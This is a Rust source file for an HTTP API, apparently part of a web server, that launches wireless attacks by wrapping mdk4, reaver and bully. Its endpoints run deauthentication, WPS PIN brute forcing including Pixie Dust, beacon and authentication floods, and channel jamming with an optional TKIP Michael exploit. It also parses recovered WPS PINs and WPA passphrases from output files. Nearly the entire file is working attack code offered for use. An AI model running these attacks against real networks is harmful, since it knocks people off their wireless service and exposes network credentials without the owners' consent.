use axum::{Json, extract::Path, http::StatusCode};
use once_cell::sync::Lazy;
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::process::Command;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};

use super::attack_registry::{
    self, ATTACK_AUTH_FLOOD, ATTACK_BEACON_FLOOD, ATTACK_DEAUTH, ATTACK_JAM, ATTACK_WPS, ATTACKS,
};
use super::common::{
    StopAttackResponse, get_interface_mode, is_valid_interface_name, is_valid_mac, run_command,
};

// [P1.4] Channel-jam hopper threads were previously `thread::spawn(loop {…})` with no
// way to stop them — they leaked one OS thread per jam invocation and kept calling
// `iw set channel` long after the attack was "stopped". We now keep an `Arc<AtomicBool>`
// per interface; the hopper checks it each tick and breaks when it flips true. The flag
// is removed and signalled in `stop_attack_by_id` once the last JAM record for that
// interface is gone.
static JAM_HOPPERS: Lazy<Mutex<HashMap<String, Arc<AtomicBool>>>> =
    Lazy::new(|| Mutex::new(HashMap::new()));

/// Returns true if any ATTACK_JAM record is still bound to `interface`.
fn jam_iface_still_active(interface: &str) -> bool {
    ATTACKS
        .lock()
        .map(|m| {
            m.values()
                .any(|r| r.attack_type == ATTACK_JAM && r.interface.as_deref() == Some(interface))
        })
        .unwrap_or(false)
}

/// Called by `stop_attack_by_id` after a record is removed. If this was the last
/// JAM attack on the interface, signal & drop its hopper.
pub fn maybe_stop_jam_hopper(attack_type: &str, interface: Option<&str>) {
    if attack_type != ATTACK_JAM {
        return;
    }
    let Some(iface) = interface else { return };
    if jam_iface_still_active(iface) {
        return; // other jam modes still running on this iface
    }
    if let Ok(mut hoppers) = JAM_HOPPERS.lock()
        && let Some(flag) = hoppers.remove(iface)
    {
        flag.store(true, Ordering::Relaxed);
        tracing::debug!("Signalled channel-jam hopper to stop on {}", iface);
    }
}

// ==================== Deauth Attack ====================

#[derive(Deserialize)]
pub struct DeauthRequest {
    pub bssid: String,              // Target AP MAC address
    pub client_mac: Option<String>, // Specific client (None = broadcast to all)
    pub count: Option<u32>,         // Number of deauth packets (None = continuous)
    pub interface: String,          // Monitor mode interface
    #[allow(dead_code)]
    pub reason: Option<u8>, // Deauth reason code (default: 7) — reserved for future use
}

#[derive(Serialize)]
pub struct AttackStartResponse {
    pub success: bool,
    pub message: String,
    pub attack_id: Option<String>,
}

pub async fn deauth_attack(
    Json(payload): Json<DeauthRequest>,
) -> Result<Json<AttackStartResponse>, StatusCode> {
    if !is_valid_mac(&payload.bssid) {
        return Ok(Json(AttackStartResponse {
            success: false,
            message: "Invalid BSSID format (expected XX:XX:XX:XX:XX:XX)".to_string(),
            attack_id: None,
        }));
    }

    if let Some(ref client) = payload.client_mac
        && !is_valid_mac(client)
    {
        return Ok(Json(AttackStartResponse {
            success: false,
            message: "Invalid client MAC format (expected XX:XX:XX:XX:XX:XX)".to_string(),
            attack_id: None,
        }));
    }

    let mode = get_interface_mode(&payload.interface);
    if mode != "monitor" {
        return Ok(Json(AttackStartResponse {
            success: false,
            message: format!(
                "Interface {} is not in monitor mode (current: {})",
                payload.interface, mode
            ),
            attack_id: None,
        }));
    }

    let mut args = vec![
        payload.interface.clone(),
        "d".to_string(),
        "-B".to_string(),
        payload.bssid.clone(),
    ];

    if let Some(ref client) = payload.client_mac {
        args.push("-S".to_string());
        args.push(client.clone());
    }

    let count = payload.count.unwrap_or(0);

    match run_command("mdk4", &args) {
        Ok(child) => {
            let target = payload.client_mac.as_deref().unwrap_or("all clients");
            let count_msg = if count == 0 {
                "continuous".to_string()
            } else {
                format!("{} packets", count)
            };
            let attack_id = attack_registry::register(
                ATTACK_DEAUTH,
                child,
                Some(format!("bssid={} target={}", payload.bssid, target)),
                Some(payload.interface.clone()),
            );
            Ok(Json(AttackStartResponse {
                success: true,
                message: format!(
                    "Deauth attack started (mdk4): {} -> {} ({}) on {}",
                    payload.bssid, target, count_msg, payload.interface
                ),
                attack_id: Some(attack_id),
            }))
        }
        Err(e) => Ok(Json(AttackStartResponse {
            success: false,
            message: format!("Failed to start deauth attack: {}. Install mdk4.", e),
            attack_id: None,
        })),
    }
}

// ==================== WPS Bruteforce Attack ====================

#[derive(Deserialize)]
pub struct WpsBruteforceRequest {
    pub interface: String,
    pub bssid: String,
    pub channel: Option<u8>,
    pub pin: Option<String>,
    pub delay: Option<u32>,
    pub lock_delay: Option<u32>,
    pub timeout: Option<u32>,
    pub no_nacks: Option<bool>,
    pub eap_terminate: Option<bool>,
    pub pixie_dust: Option<bool>,
    pub tool: Option<String>,
    pub verbose: Option<bool>,
}

#[derive(Serialize)]
pub struct WpsBruteforceResponse {
    pub success: bool,
    pub message: String,
    pub attack_id: Option<String>,
    pub tool: String,
    pub output_file: Option<String>,
}

pub async fn wps_bruteforce_attack(
    Json(payload): Json<WpsBruteforceRequest>,
) -> Result<Json<WpsBruteforceResponse>, StatusCode> {
    use std::fs;

    if !is_valid_mac(&payload.bssid) {
        return Ok(Json(WpsBruteforceResponse {
            success: false,
            message: "Invalid BSSID format (expected XX:XX:XX:XX:XX:XX)".to_string(),
            attack_id: None,
            tool: "none".to_string(),
            output_file: None,
        }));
    }

    let mode = get_interface_mode(&payload.interface);
    if mode != "monitor" {
        return Ok(Json(WpsBruteforceResponse {
            success: false,
            message: format!(
                "Interface {} is not in monitor mode (current: {})",
                payload.interface, mode
            ),
            attack_id: None,
            tool: "none".to_string(),
            output_file: None,
        }));
    }

    let output_dir = "/tmp/agent_wps";
    let _ = fs::create_dir_all(output_dir);
    let output_file = format!("{}/wps_{}.txt", output_dir, payload.bssid.replace(":", ""));

    let tool_preference = payload.tool.as_deref().unwrap_or("auto");

    let reaver_available = Command::new("which")
        .arg("reaver")
        .output()
        .map(|o| o.status.success())
        .unwrap_or(false);
    let bully_available = Command::new("which")
        .arg("bully")
        .output()
        .map(|o| o.status.success())
        .unwrap_or(false);

    let use_tool = match tool_preference {
        "reaver" => {
            if reaver_available {
                "reaver"
            } else {
                return Ok(Json(WpsBruteforceResponse {
                    success: false,
                    message: "Reaver not installed".to_string(),
                    attack_id: None,
                    tool: "none".to_string(),
                    output_file: None,
                }));
            }
        }
        "bully" => {
            if bully_available {
                "bully"
            } else {
                return Ok(Json(WpsBruteforceResponse {
                    success: false,
                    message: "Bully not installed".to_string(),
                    attack_id: None,
                    tool: "none".to_string(),
                    output_file: None,
                }));
            }
        }
        _ => {
            if reaver_available {
                "reaver"
            } else if bully_available {
                "bully"
            } else {
                return Ok(Json(WpsBruteforceResponse {
                    success: false,
                    message: "No WPS attack tools available. Install reaver or bully.".to_string(),
                    attack_id: None,
                    tool: "none".to_string(),
                    output_file: None,
                }));
            }
        }
    };

    let child = if use_tool == "reaver" {
        let mut args: Vec<String> = vec![
            "-i".to_string(),
            payload.interface.clone(),
            "-b".to_string(),
            payload.bssid.clone(),
        ];
        if let Some(channel) = payload.channel {
            args.push("-c".to_string());
            args.push(channel.to_string());
        }
        if let Some(ref pin) = payload.pin {
            args.push("-p".to_string());
            args.push(pin.clone());
        }
        let delay = payload.delay.unwrap_or(1);
        args.push("-d".to_string());
        args.push(delay.to_string());
        if let Some(lock_delay) = payload.lock_delay {
            args.push("-l".to_string());
            args.push(lock_delay.to_string());
        }
        let timeout = payload.timeout.unwrap_or(5);
        args.push("-t".to_string());
        args.push(timeout.to_string());
        if payload.no_nacks.unwrap_or(false) {
            args.push("-N".to_string());
        }
        if payload.eap_terminate.unwrap_or(false) {
            args.push("-E".to_string());
        }
        if payload.pixie_dust.unwrap_or(false) {
            args.push("-K".to_string());
            args.push("1".to_string());
        }
        if payload.verbose.unwrap_or(false) {
            args.push("-vvv".to_string());
        }
        args.push("-s".to_string());
        args.push(output_file.clone());

        run_command("reaver", &args)
    } else {
        let mut args: Vec<String> = vec![
            payload.interface.clone(),
            "-b".to_string(),
            payload.bssid.clone(),
        ];
        if let Some(channel) = payload.channel {
            args.push("-c".to_string());
            args.push(channel.to_string());
        }
        if let Some(ref pin) = payload.pin {
            args.push("-p".to_string());
            args.push(pin.clone());
        }
        if payload.pixie_dust.unwrap_or(false) {
            args.push("-d".to_string());
        }
        if payload.verbose.unwrap_or(false) {
            args.push("-v".to_string());
            args.push("4".to_string());
        }
        run_command("bully", &args)
    };

    match child {
        Ok(child) => {
            let attack_type = if payload.pixie_dust.unwrap_or(false) {
                "Pixie Dust"
            } else if payload.pin.is_some() {
                "PIN test"
            } else {
                "brute force"
            };
            let attack_id = attack_registry::register(
                ATTACK_WPS,
                child,
                Some(format!("bssid={} tool={}", payload.bssid, use_tool)),
                Some(payload.interface.clone()),
            );
            Ok(Json(WpsBruteforceResponse {
                success: true,
                message: format!(
                    "WPS {} attack started against {} using {}",
                    attack_type, payload.bssid, use_tool
                ),
                attack_id: Some(attack_id),
                tool: use_tool.to_string(),
                output_file: Some(output_file),
            }))
        }
        Err(e) => Ok(Json(WpsBruteforceResponse {
            success: false,
            message: format!("Failed to start WPS attack: {}", e),
            attack_id: None,
            tool: use_tool.to_string(),
            output_file: None,
        })),
    }
}

#[derive(Serialize)]
pub struct WpsStatusResponse {
    pub running: bool,
    pub progress: Option<String>,
    pub pin_found: Option<String>,
    pub psk_found: Option<String>,
}

pub async fn get_wps_status(
    Path(bssid): Path<String>,
) -> Result<Json<WpsStatusResponse>, StatusCode> {
    use std::fs;

    let output_file = format!("/tmp/agent_wps/wps_{}.txt", bssid.replace(":", ""));

    // A WPS attack targeting this bssid is "running" iff a tracked attack has
    // it in the target string. Read from the authoritative registry.
    let running = attack_registry::snapshot().iter().any(|s| {
        s.attack_type == ATTACK_WPS && s.target.as_deref().is_some_and(|t| t.contains(&bssid))
    });

    let mut pin_found = None;
    let mut psk_found = None;
    let mut progress = None;

    if let Ok(content) = fs::read_to_string(&output_file) {
        for line in content.lines() {
            if (line.contains("WPS PIN:") || line.contains("Pin:"))
                && let Some(pin) = line.split(':').next_back()
            {
                pin_found = Some(pin.trim().to_string());
            }
            if (line.contains("WPA PSK:") || line.contains("PSK:"))
                && let Some(psk) = line.split(':').next_back()
            {
                psk_found = Some(psk.trim().to_string());
            }
            if line.contains('%') {
                progress = Some(line.trim().to_string());
            }
        }
    }

    Ok(Json(WpsStatusResponse {
        running,
        progress,
        pin_found,
        psk_found,
    }))
}

// ==================== Active Attacks ====================

pub use super::attack_registry::AttackSummary;

#[derive(Serialize)]
pub struct ActiveAttacksResponse {
    pub success: bool,
    pub count: usize,
    pub attacks: Vec<AttackSummary>,
}

pub async fn get_active_attacks() -> Json<ActiveAttacksResponse> {
    let attacks = attack_registry::snapshot();
    Json(ActiveAttacksResponse {
        success: true,
        count: attacks.len(),
        attacks,
    })
}

// ==================== Stop Attack By ID ====================

#[derive(Deserialize)]
pub struct StopAttackByIdRequest {
    pub attack_id: String,
}

pub async fn stop_attack_by_id(
    Json(payload): Json<StopAttackByIdRequest>,
) -> Json<StopAttackResponse> {
    let Some(rec) = attack_registry::remove(&payload.attack_id) else {
        return Json(StopAttackResponse {
            success: false,
            message: format!("Unknown attack_id: {}", payload.attack_id),
        });
    };

    let attack_type = rec.attack_type;
    let interface = rec.interface.clone();
    let pid = rec.child.id() as i32;
    let mut child = rec.child;

    // Graceful: SIGTERM, wait briefly, then SIGKILL. No shell, no pkill patterns.
    // run_command() setsid()s each child into its own process group (pgid == pid),
    // so we signal the whole group (`-pid`) to also catch any helpers the tool
    // forked, plus the direct pid. `kill(-pid)` on a group that doesn't exist (if
    // setsid somehow failed) just returns ESRCH, which we ignore.
    unsafe {
        libc::kill(-pid, libc::SIGTERM);
        libc::kill(pid, libc::SIGTERM);
    }
    tokio::time::sleep(std::time::Duration::from_millis(500)).await;
    unsafe {
        libc::kill(-pid, libc::SIGKILL); // group SIGKILL
    }
    let _ = child.kill(); // direct SIGKILL — no-op if already exited
    let _ = child.try_wait(); // reap if it's a zombie; main.rs::waitpid(-1) covers otherwise

    // [P1.4] If this was the last ATTACK_JAM record for this interface, stop the
    // channel-hopping thread that was started alongside it.
    maybe_stop_jam_hopper(attack_type, interface.as_deref());

    Json(StopAttackResponse {
        success: true,
        message: format!("Stopped {} attack", attack_type),
    })
}

// ==================== Beacon Flood Attack ====================

#[derive(Deserialize)]
pub struct BeaconFloodRequest {
    pub interface: String,
    pub ssid: Option<String>,
    pub bssid: Option<String>,
    pub count: Option<u32>,
    pub speed: Option<u32>,
    pub channel: Option<u8>,
    pub wpa: Option<bool>,
}

pub async fn beacon_flood_attack(
    Json(payload): Json<BeaconFloodRequest>,
) -> Result<Json<AttackStartResponse>, StatusCode> {
    use std::fs::File;
    use std::io::Write;

    let mode = get_interface_mode(&payload.interface);
    if mode != "monitor" {
        return Ok(Json(AttackStartResponse {
            success: false,
            message: format!(
                "Interface {} is not in monitor mode (current: {})",
                payload.interface, mode
            ),
            attack_id: None,
        }));
    }

    if let Some(ref bssid) = payload.bssid
        && !is_valid_mac(bssid)
    {
        return Ok(Json(AttackStartResponse {
            success: false,
            message: "Invalid BSSID format (expected XX:XX:XX:XX:XX:XX)".to_string(),
            attack_id: None,
        }));
    }

    if let Some(channel) = payload.channel {
        let _ = Command::new("iw")
            .args([
                "dev",
                &payload.interface,
                "set",
                "channel",
                &channel.to_string(),
            ])
            .output();
    }

    let mut args: Vec<String> = vec![payload.interface.clone(), "b".to_string()];

    if let Some(ref ssid) = payload.ssid {
        let ssid_file = "/tmp/agent_beacon_ssid.txt";
        let count = payload.count.unwrap_or(50);
        if let Ok(mut file) = File::create(ssid_file) {
            for i in 0..count {
                if count == 1 {
                    let _ = writeln!(file, "{}", ssid);
                } else {
                    let _ = writeln!(file, "{}-{}", ssid, i);
                }
            }
        }
        args.push("-f".to_string());
        args.push(ssid_file.to_string());
    }

    if let Some(ref bssid) = payload.bssid {
        args.push("-m".to_string());
        args.push(bssid.clone());
    }

    if payload.wpa.unwrap_or(false) {
        args.push("-w".to_string());
    }

    let speed = payload.speed.unwrap_or(50);
    args.push("-s".to_string());
    args.push(speed.to_string());

    match run_command("mdk4", &args) {
        Ok(child) => {
            let ssid_msg = payload.ssid.as_deref().unwrap_or("random SSIDs");
            let count = payload.count.unwrap_or(50);
            let attack_id = attack_registry::register(
                ATTACK_BEACON_FLOOD,
                child,
                Some(format!("ssid={} count={}", ssid_msg, count)),
                Some(payload.interface.clone()),
            );
            Ok(Json(AttackStartResponse {
                success: true,
                message: format!(
                    "Beacon flood started (mdk4): {} ({} APs, {} pps) on {}",
                    ssid_msg, count, speed, payload.interface
                ),
                attack_id: Some(attack_id),
            }))
        }
        Err(e) => Ok(Json(AttackStartResponse {
            success: false,
            message: format!("Failed to start beacon flood: {}. Install mdk4.", e),
            attack_id: None,
        })),
    }
}

// ==================== Auth Flood Attack ====================

#[derive(Deserialize)]
pub struct AuthFloodRequest {
    pub interface: String,
    pub bssid: Option<String>,
    pub source_mac: Option<String>,
    #[allow(dead_code)]
    pub mac_mode: Option<String>,
    pub speed: Option<u32>,
    #[allow(dead_code)]
    pub burst_count: Option<u32>,
    pub channel: Option<u8>,
    pub use_real_oui: Option<bool>,
    pub intelligent: Option<bool>,
}

#[derive(Serialize)]
pub struct AuthFloodResponse {
    pub success: bool,
    pub message: String,
    pub attack_id: Option<String>,
    pub mode: String,
}

pub async fn auth_flood_attack(
    Json(payload): Json<AuthFloodRequest>,
) -> Result<Json<AuthFloodResponse>, StatusCode> {
    let mode = get_interface_mode(&payload.interface);
    if mode != "monitor" {
        return Ok(Json(AuthFloodResponse {
            success: false,
            message: format!(
                "Interface {} is not in monitor mode (current: {})",
                payload.interface, mode
            ),
            attack_id: None,
            mode: "error".to_string(),
        }));
    }

    if let Some(ref bssid) = payload.bssid
        && !is_valid_mac(bssid)
    {
        return Ok(Json(AuthFloodResponse {
            success: false,
            message: "Invalid BSSID format (expected XX:XX:XX:XX:XX:XX)".to_string(),
            attack_id: None,
            mode: "error".to_string(),
        }));
    }

    if let Some(ref mac) = payload.source_mac
        && !is_valid_mac(mac)
    {
        return Ok(Json(AuthFloodResponse {
            success: false,
            message: "Invalid source MAC format (expected XX:XX:XX:XX:XX:XX)".to_string(),
            attack_id: None,
            mode: "error".to_string(),
        }));
    }

    if let Some(channel) = payload.channel {
        let _ = Command::new("iw")
            .args([
                "dev",
                &payload.interface,
                "set",
                "channel",
                &channel.to_string(),
            ])
            .output();
    }

    let mut args: Vec<String> = vec![payload.interface.clone(), "a".to_string()];

    let attack_mode: String;

    if payload.intelligent.unwrap_or(false) {
        if let Some(ref bssid) = payload.bssid {
            args.push("-i".to_string());
            args.push(bssid.clone());
            attack_mode = "intelligent".to_string();
        } else {
            return Ok(Json(AuthFloodResponse {
                success: false,
                message: "Intelligent mode requires a target BSSID".to_string(),
                attack_id: None,
                mode: "error".to_string(),
            }));
        }
    } else if let Some(ref bssid) = payload.bssid {
        args.push("-a".to_string());
        args.push(bssid.clone());
        attack_mode = "targeted".to_string();
    } else {
        attack_mode = "broadcast".to_string();
    }

    if payload.use_real_oui.unwrap_or(true) {
        args.push("-m".to_string());
    }

    let speed = payload.speed.unwrap_or(50);
    args.push("-s".to_string());
    args.push(speed.to_string());

    match run_command("mdk4", &args) {
        Ok(child) => {
            let target = payload.bssid.as_deref().unwrap_or("all APs");
            let attack_id = attack_registry::register(
                ATTACK_AUTH_FLOOD,
                child,
                Some(format!("target={} mode={}", target, attack_mode)),
                Some(payload.interface.clone()),
            );
            Ok(Json(AuthFloodResponse {
                success: true,
                message: format!(
                    "Auth flood started (mdk4): {} ({} mode, {} pps) on {}",
                    target, attack_mode, speed, payload.interface
                ),
                attack_id: Some(attack_id),
                mode: attack_mode,
            }))
        }
        Err(e) => Ok(Json(AuthFloodResponse {
            success: false,
            message: format!("Failed to start auth flood: {}. Install mdk4.", e),
            attack_id: None,
            mode: "error".to_string(),
        })),
    }
}

// ==================== Channel Jam Attack ====================

#[derive(Deserialize)]
pub struct ChannelJamRequest {
    pub interface: String,
    pub channel: Option<u8>,
    pub channels: Option<Vec<u8>>,
    pub mode: Option<String>,
    pub target_bssid: Option<String>,
    pub intensity: Option<String>,
    pub speed: Option<u32>,
    pub dwell_time: Option<u32>,
    pub tkip_exploit: Option<bool>,
}

#[derive(Serialize)]
pub struct ChannelJamResponse {
    pub success: bool,
    pub message: String,
    pub attack_ids: Vec<String>,
    pub mode: String,
    pub channels: Vec<u8>,
}

pub async fn channel_jam_attack(
    Json(payload): Json<ChannelJamRequest>,
) -> Result<Json<ChannelJamResponse>, StatusCode> {
    use std::fs::File;
    use std::io::Write;

    // [P1.4] Validate interface before it reaches any shell-argv path.
    if !is_valid_interface_name(&payload.interface) {
        return Ok(Json(ChannelJamResponse {
            success: false,
            message: format!("Invalid interface name: {}", payload.interface),
            attack_ids: vec![],
            mode: "error".to_string(),
            channels: vec![],
        }));
    }

    let mode = get_interface_mode(&payload.interface);
    if mode != "monitor" {
        return Ok(Json(ChannelJamResponse {
            success: false,
            message: format!(
                "Interface {} is not in monitor mode (current: {})",
                payload.interface, mode
            ),
            attack_ids: vec![],
            mode: "error".to_string(),
            channels: vec![],
        }));
    }

    if let Some(ref bssid) = payload.target_bssid
        && !is_valid_mac(bssid)
    {
        return Ok(Json(ChannelJamResponse {
            success: false,
            message: "Invalid target BSSID format".to_string(),
            attack_ids: vec![],
            mode: "error".to_string(),
            channels: vec![],
        }));
    }

    let channels: Vec<u8> = if let Some(ref chs) = payload.channels {
        chs.clone()
    } else if let Some(ch) = payload.channel {
        vec![ch]
    } else {
        vec![1]
    };

    if channels.len() == 1 {
        let _ = Command::new("iw")
            .args([
                "dev",
                &payload.interface,
                "set",
                "channel",
                &channels[0].to_string(),
            ])
            .output();
    }

    let base_speed = if let Some(speed) = payload.speed {
        speed
    } else {
        match payload.intensity.as_deref().unwrap_or("medium") {
            "low" => 25,
            "medium" => 50,
            "high" => 100,
            "extreme" => 200,
            _ => 50,
        }
    };

    let jam_mode = payload
        .mode
        .clone()
        .unwrap_or_else(|| "combined".to_string());
    let mut attack_ids: Vec<String> = vec![];
    let mut started_modes: Vec<String> = vec![];

    let target_file = "/tmp/agent_jam_targets.txt";
    if let Some(ref bssid) = payload.target_bssid
        && let Ok(mut file) = File::create(target_file)
    {
        let _ = writeln!(file, "{}", bssid);
    }

    let target_desc = payload
        .target_bssid
        .clone()
        .unwrap_or_else(|| "broadcast".to_string());

    if jam_mode == "deauth" || jam_mode == "combined" {
        let mut args = vec![payload.interface.clone(), "d".to_string()];
        if let Some(ref bssid) = payload.target_bssid {
            args.push("-B".to_string());
            args.push(bssid.clone());
        }
        args.push("-s".to_string());
        args.push(base_speed.to_string());

        if let Ok(child) = run_command("mdk4", &args) {
            let id = attack_registry::register(
                ATTACK_JAM,
                child,
                Some(format!("jam:deauth target={}", target_desc)),
                Some(payload.interface.clone()),
            );
            attack_ids.push(id);
            started_modes.push("deauth".to_string());
        }
    }

    if jam_mode == "beacon" || jam_mode == "combined" {
        let mut args = vec![
            payload.interface.clone(),
            "b".to_string(),
            "-s".to_string(),
            base_speed.to_string(),
        ];
        if channels.len() == 1 {
            args.push("-c".to_string());
            args.push(channels[0].to_string());
        }

        if let Ok(child) = run_command("mdk4", &args) {
            let id = attack_registry::register(
                ATTACK_JAM,
                child,
                Some(format!("jam:beacon target={}", target_desc)),
                Some(payload.interface.clone()),
            );
            attack_ids.push(id);
            started_modes.push("beacon".to_string());
        }
    }

    if jam_mode == "cts" || jam_mode == "combined" {
        let mut args = vec![
            payload.interface.clone(),
            "x".to_string(),
            "0".to_string(),
            "-s".to_string(),
            base_speed.to_string(),
        ];
        if let Some(ref bssid) = payload.target_bssid {
            args.push("-t".to_string());
            args.push(bssid.clone());
        }

        if let Ok(child) = run_command("mdk4", &args) {
            let id = attack_registry::register(
                ATTACK_JAM,
                child,
                Some(format!("jam:eapol target={}", target_desc)),
                Some(payload.interface.clone()),
            );
            attack_ids.push(id);
            started_modes.push("eapol".to_string());
        }
    }

    if payload.tkip_exploit.unwrap_or(false)
        && let Some(ref bssid) = payload.target_bssid
    {
        let args = vec![
            payload.interface.clone(),
            "m".to_string(),
            "-t".to_string(),
            bssid.clone(),
        ];

        if let Ok(child) = run_command("mdk4", &args) {
            let id = attack_registry::register(
                ATTACK_JAM,
                child,
                Some(format!("jam:tkip_michael target={}", target_desc)),
                Some(payload.interface.clone()),
            );
            attack_ids.push(id);
            started_modes.push("tkip_michael".to_string());
        }
    }

    if channels.len() > 1 {
        let interface = payload.interface.clone();
        let dwell = payload.dwell_time.unwrap_or(500);
        let chs = channels.clone();

        // [P1.4] Register a per-interface stop flag so stop_attack_by_id() can break
        // the hopper loop. Replace any pre-existing flag for the same interface (the
        // previous hopper will see the new flag's owner's drop and our new `store(true)`).
        let stop_flag = Arc::new(AtomicBool::new(false));
        if let Ok(mut hoppers) = JAM_HOPPERS.lock()
            && let Some(old) = hoppers.insert(interface.clone(), stop_flag.clone())
        {
            old.store(true, Ordering::Relaxed);
        }
        let thread_flag = stop_flag.clone();

        std::thread::spawn(move || {
            'hop: loop {
                for ch in &chs {
                    if thread_flag.load(Ordering::Relaxed) {
                        break 'hop;
                    }
                    tracing::debug!("Executing: iw dev {} set channel {}", interface, ch);
                    let _ = Command::new("iw")
                        .args(["dev", &interface, "set", "channel", &ch.to_string()])
                        .output();
                    std::thread::sleep(std::time::Duration::from_millis(dwell as u64));
                }
            }
            tracing::debug!("Channel-jam hopper for {} exited cleanly", interface);
        });
    }

    if attack_ids.is_empty() {
        return Ok(Json(ChannelJamResponse {
            success: false,
            message: "Failed to start any jamming processes. Install mdk4.".to_string(),
            attack_ids: vec![],
            mode: "error".to_string(),
            channels: vec![],
        }));
    }

    let intensity_str = payload.intensity.as_deref().unwrap_or("medium");
    let modes_str = started_modes.join("+");

    Ok(Json(ChannelJamResponse {
        success: true,
        message: format!(
            "Channel jamming started: {} mode, {} intensity, {} pps, channels {:?}",
            modes_str, intensity_str, base_speed, channels
        ),
        attack_ids,
        mode: modes_str,
        channels,
    }))
}
